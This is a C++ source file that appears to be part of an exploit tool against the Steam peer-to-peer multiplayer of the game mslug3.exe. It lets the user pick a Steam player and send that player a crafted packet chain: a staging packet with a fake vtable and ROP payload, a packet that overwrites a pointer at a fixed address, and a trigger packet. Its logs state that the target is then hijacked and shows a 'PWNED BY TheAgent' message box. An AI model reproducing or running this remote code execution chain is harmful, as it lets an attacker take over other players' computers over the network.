#include "app.h"
#include "steam_api.h"
#include "packets.h"
#include "rpc.h"

bool send_pkt(SteamApi& api, uint64_t id, const std::vector<uint8_t>& p, const char* what) {
    bool ok = false;
    const char* via = "?";
    if (g_agent_ok) {
        via = "agent-in-game";
        ok = agent_send(id, p);
        if (!ok) { refresh_lobby(); if (g_agent_ok) ok = agent_send(id, p); via = g_agent_ok ? "agent-in-game" : "agent-lost"; }
    } else if (api.networking && api.SendP2PPacket) {
        via = "external-steam";
        ok = api.SendP2PPacket(api.networking, id, p.data(), (uint32_t)p.size(), k_EP2PSendReliable, 0);
    } else {
        log_line("no send path: agent not connected and Steam API unavailable");
        return false;
    }
    char buf[256];
    snprintf(buf, sizeof(buf), "SendP2PPacket[%s](%s, %u bytes) -> %s (steamid %llu)", via, what, (unsigned)p.size(),
             ok ? "OK" : "FAILED", (unsigned long long)id);
    log_line(buf);
    return ok;
}

void do_local_chain(SteamApi& api) {
    (void)api;
    if (!g_agent_ok) { log_line("local self-test needs the in-game agent (inject into mslug3.exe first)"); return; }
    log_line("local self-test: feeding packets straight into the game's parser 0x456f10 (no session / no second player needed)");
    if (g_prestep) { bool ok = agent_local(build_cmd2(0x52c0ac, 0xFFFFFFFFu, 0)); log_line(std::string("  B0 cmd2 idx=1 -> ") + (ok ? "OK" : "failed")); }
    { bool ok = agent_local(build_stage()); log_line(std::string("  A stage -> ") + (ok ? "OK" : "failed")); }
    bool ok = agent_local_pair(build_cmd2(TARGET_PTR, FAKE_OBJ, 0), build_cmd0());
    log_line(std::string("  B1+C burst (B1 cmd2 [0x4f07c4]=0x9d5000, C cmd0 trigger) -> ") + (ok ? "OK" : "no answer (game process exited / hijacked)"));
    log_line("  target should now show the \"PWNED BY TheAgent </3\" message box");
}

void do_send_chain(SteamApi& api, uint64_t id) {
    if (!id) { log_line("no player selected"); return; }
    if (g_agent_ok && id == g_agent_self_id) {
        log_line("selected player is yourself -> running the LOCAL in-process trigger instead of a P2P send");
        do_local_chain(api);
        return;
    }
    if (g_agent_ok) {
        bool a = agent_accept(id);
        log_line(std::string("agent AcceptP2PSessionWithUser -> ") + (a ? "OK" : "failed"));
    } else if (api.AcceptP2PSessionWithUser) {
        bool a = api.AcceptP2PSessionWithUser(api.networking, id);
        log_line(std::string("AcceptP2PSessionWithUser -> ") + (a ? "true" : "false"));
    }
    if (g_prestep) send_pkt(api, id, build_cmd2(0x52c0ac, 0xFFFFFFFFu, 0), "B0 cmd2 idx=1 (short-circuit avatar branch)");
    auto stage = build_stage();
    send_pkt(api, id, stage, "A stage (fake vtable+ROP)");
    if (g_agent_ok) {

        bool ok = agent_send_pair(id, build_cmd2(TARGET_PTR, FAKE_OBJ, 0), build_cmd0());
        char buf[256];
        snprintf(buf, sizeof(buf), "SendP2PPacket[agent-in-game](B1+C burst: B1 cmd2 -> [0x4f07c4]=0x9d5000, C cmd0 trigger) -> %s (steamid %llu)",
                 ok ? "OK" : "FAILED", (unsigned long long)id);
        log_line(buf);
    } else {
        send_pkt(api, id, build_cmd2(TARGET_PTR, FAKE_OBJ, 0), "B1 cmd2 -> [0x4f07c4]=0x9d5000");
        send_pkt(api, id, build_cmd0(), "C cmd0 trigger");
    }
    log_line("chain sent - target is hijacked on its next GGPO poll (batcher 0x4a7350)");
}

void poll_incoming(SteamApi& api) {
    if (!api.networking || !api.IsP2PPacketAvailable || !api.ReadP2PPacket) { log_line("ReadP2PPacket unavailable"); return; }
    static uint8_t buf[0x4000];
    for (int ch = 0; ch <= 2; ch++) {
        uint32_t avail = 0;
        int guard = 0;
        while (api.IsP2PPacketAvailable(api.networking, &avail, ch) && avail && guard++ < 32) {
            uint32_t sz = 0; uint64_t from = 0;
            if (avail > sizeof(buf)) avail = sizeof(buf);
            if (!api.ReadP2PPacket(api.networking, buf, avail, &sz, &from, ch)) break;
            char head[128]; size_t hn = sz < 24 ? sz : 24; std::string hex; char hb[8];
            for (size_t i = 0; i < hn; i++) { snprintf(hb, sizeof(hb), "%02x ", buf[i]); hex += hb; }
            snprintf(head, sizeof(head), "incoming ch%d from %llu: %u bytes [%s]", ch, (unsigned long long)from, sz, hex.c_str());
            log_line(head);
        }
    }
}
